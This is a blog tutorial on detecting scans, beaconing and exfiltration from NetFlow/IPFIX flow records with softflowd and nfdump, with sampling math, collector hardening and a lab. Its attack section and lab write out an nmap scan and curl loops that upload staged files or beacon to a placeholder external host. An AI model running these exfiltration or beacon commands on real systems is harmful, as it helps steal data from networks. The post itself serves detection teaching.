---
title: "NetFlow and IPFIX: detecting attacks from flow records"
description: "When you can't (or don't want to) capture every packet, flow records tell you who talks to whom, how much and for how long. How exporters and collectors work, what you see with nfdump and how sampling and timeouts change what you can detect."
slug: "netflow-ipfix-flow-analysis"
date: 2026-12-01T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Packet Analysis
    - Linux
    - Attacks
keywords:
    - NetFlow
    - IPFIX
    - flow record
    - nfdump
    - softflowd
    - campionamento
image: "cover-en.jpg"
toc: true
math: true
links:
  - title: "RFC 7011 — IPFIX Protocol Specification"
    description: "The IETF standard protocol for exporting flow records."
    website: https://www.rfc-editor.org/rfc/rfc7011
  - title: "RFC 3954 — Cisco NetFlow Version 9"
    description: "The template-based format IPFIX derives from."
    website: https://www.rfc-editor.org/rfc/rfc3954
  - title: "RFC 5470 — IPFIX Architecture"
    description: "Architecture of observation point, metering process, exporter and collector."
    website: https://www.rfc-editor.org/rfc/rfc5470
  - title: "nfdump — repository ufficiale"
    description: "Open source suite to collect and query NetFlow/IPFIX flows."
    website: https://github.com/phaag/nfdump
---

## Why it matters

A full pcap answers everything, but it costs: on a 10 Gbit/s uplink it's over 1 GB per second. Nobody keeps that for months. **Flow records** are the compromise: for each conversation you keep one line of metadata (5-tuple, bytes, packets, TCP flags, timestamps) and throw the payload away. A record weighs about 50–100 bytes, so the same network produces megabytes per minute instead of gigabytes.

For security that goes a long way: scans, beaconing, exfiltration, DDoS and lateral movement are all *behavioural patterns*, not content. And it works on encrypted traffic too, where DPI sees nothing (see [Zeek]({{< relref "post/zeek-network-security-monitoring" >}}) for the application log side and [Egress filtering]({{< relref "post/egress-filtering-data-exfiltration" >}}) for outbound policy).

## How it works

The RFC 5470 architecture has three roles: the **metering process** (on the router, switch or a Linux sensor) aggregates packets into flows; the **exporter** sends the records over UDP; the **collector** stores and queries them.

```mermaid
flowchart LR
    P[Packets on the interface] --> M[Metering process<br/>flow cache]
    M -->|active/inactive timeout<br/>or FIN/RST| E[Exporter]
    E -->|IPFIX over UDP 4739<br/>template + data record| C[nfcapd collector]
    C --> S[(Rotating storage)]
    S --> Q[nfdump / SIEM / alerts]
```

A flow is the set of packets with the same 5-tuple (source/destination IP, ports, protocol) seen in the same interval. The record is exported when:

- the flow has been **idle** for `inactive_timeout` (typically 15–30 s) or ends with FIN/RST;
- the flow has been active for longer than `active_timeout` (typically 60–300 s): a long session generates several records.

These timeouts matter for security: a slow exfiltration lasting hours shows up as many small records, and a beacon every 60 s as many identical short flows.

On fast networks the exporter uses **sampling**, 1 packet every $N$ (RFC 5476). The probability that a flow of $n$ packets is seen at least once is:

$$P_{\text{visto}} = 1-\left(1-\frac{1}{N}\right)^{n}$$

With $N=1000$, a SYN scan with 1 packet per port has $P\approx 0{,}1\%$ of being seen: it vanishes. A flood of 10⁶ packets has $P\approx 1$. So sampling is great for volumetric attacks and blind to small flows.

## The attack (and how it looks in flows)

A compromised host does internal reconnaissance and then exfiltrates. On the attacker side:

```bash
# horizontal scan of a /24 on the SMB port
nmap -sS -p 445 -T4 --min-rate 500 10.0.20.0/24

# slow exfiltration, 1 MB chunks every minute
while read -r chunk; do
  curl -s -T "$chunk" https://203.0.113.50/up/
  sleep 60
done < <(ls /tmp/stage/*)
```

On a Linux sensor, `softflowd` is enough to generate the records, and `nfcapd` to collect them:

```bash
softflowd -i eth0 -n 127.0.0.1:2055 -v 10 -t maxlife=300 -t expint=15
nfcapd -w -D -l /var/cache/nfdump -p 2055 -t 300
```

Then you query. A horizontal scan is a single source with lots of 1-packet flows towards different destinations, the same port and no complete reply:

```bash
# sources with more than 100 distinct destinations on 445
nfdump -R /var/cache/nfdump -q -A srcip -s srcip/flows \
  'proto tcp and dst port 445 and packets < 3' -n 10

# beaconing: same client, same destination, many small flows
nfdump -R /var/cache/nfdump -q -A srcip,dstip,dstport \
  -o 'fmt:%sa %da %dp %fl %byt' 'dst port 443 and bytes < 5000' | sort -k4 -nr | head

# exfiltration: top 10 by outbound bytes to the Internet
nfdump -R /var/cache/nfdump -s dstip/bytes -n 10 \
  'src net 10.0.0.0/8 and not dst net 10.0.0.0/8'
```

A robust indicator of beaconing is regularity: if $t_i$ are the start times of the flows for a pair, the coefficient of variation $\mathrm{CV}=\sigma/\mu$ of the intervals tends to 0 for a beacon with little jitter and goes above 1 for human traffic.

## The defence

Three moves: export wherever it's needed, pick timeouts and sampling that match what you want to see, turn queries into alerts. The collector must be protected: export travels over UDP without authentication, so it can be forged. Accept records only from known exporters.

```text {hl_lines=[3,4,7]}
table inet flowcollector {
  chain input {
    type filter hook input priority 0; policy drop;
    ip saddr { 10.0.0.1, 10.0.0.2 } udp dport 2055 accept
    ct state established,related accept
    iifname "lo" accept
    ip saddr 10.0.99.0/24 tcp dport 22 accept
  }
}
```

On a Cisco IOS-XE router, IPFIX/Flexible NetFlow export with explicit sampling:

```text {hl_lines=[2,6,9]}
flow exporter FE-SEC
 destination 10.0.99.10
 transport udp 2055
 export-protocol ipfix
flow monitor FM-SEC
 exporter FE-SEC
 cache timeout active 60
 cache timeout inactive 15
 record netflow ipv4 original-input
interface GigabitEthernet0/0/1
 ip flow monitor FM-SEC input
```

Practical rules:

- **Short active timeout** (60 s) to spot long exfiltrations quickly.
- **No sampling** at the edges where traffic allows it; high sampling only on core links for volumetric attacks.
- **Export outbound too**, not just inbound, or you'll lose half of the conversations.
- Send the alerts (scans, top talkers, beacons) to the [SIEM]({{< relref "post/siem-log-correlation" >}}) and correlate them with DNS and authentication.
- Synchronise your clocks ([secure NTP]({{< relref "post/ntp-security-nts" >}})): without consistent timestamps, correlating across exporters is useless.

Honest limits: flows don't say *what* was transferred, they don't see traffic that doesn't cross an observation point, and they are useless against an attacker who stays below the thresholds. They sit alongside Zeek and Suricata, they don't replace them.

## Lab

With containerlab or two Linux namespaces: `client` (10.0.20.5), `server` (10.0.20.10) and a bridge with `softflowd` + `nfcapd`.

1. Generate a horizontal scan with `nmap` on 10.0.20.0/24 port 445 and find the source with `nfdump`.
2. Set `softflowd` to 1:100 sampling (`-s 100`) and repeat: how many targets do you still see? Compare with $1-(1-1/N)^n$.
3. Simulate a beacon with `while true; do curl -s https://203.0.113.50/; sleep 30; done` and compute the CV of the intervals.

{{< rawhtml >}}
<details><summary>Solution</summary>

<p><b>1.</b> <code>nfdump -R /var/cache/nfdump -A srcip -s srcip/flows 'dst port 445'</code> shows <code>10.0.20.5</code> with ~254 flows, almost all with 1 or 2 packets and flags <code>S</code> or <code>.A..RS.</code>.</p>

<p><b>2.</b> Each flow has <code>n=1</code> SYN packet: the probability of sampling it is $1/N = 1\%$, so out of 254 hosts you see ~2–3. The scan looks almost invisible: that is the blind spot of sampling on small flows. Fix: 1:1 sampling at the perimeter, or detect scans with an IDS ([Port scanning]({{< relref "post/port-scanning-nmap-detection" >}})).</p>

<p><b>3.</b> The intervals are ~30 s ± a few tenths: $\mu\approx 30$, $\sigma<1$, so $\mathrm{CV}<0{,}05$. Human traffic typically has CV &gt; 1. A CV that low on a fixed pair towards an external IP is a C2 candidate to investigate.</p>

</details>
{{< /rawhtml >}}

## Conclusion

Flow records are the network's low-resolution camera: they can't read number plates, but they show who goes by, when and how much. They're cheap, they keep months of history, they work on encrypted traffic and they cover the blind spot of those who capture only suspicious packets. The price is resolution: choose timeouts and sampling carefully, protect the collector and use flows to generate hypotheses that you then check with Zeek, Suricata or a targeted pcap.

**Next in the series:** more deep dives on the way · [Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
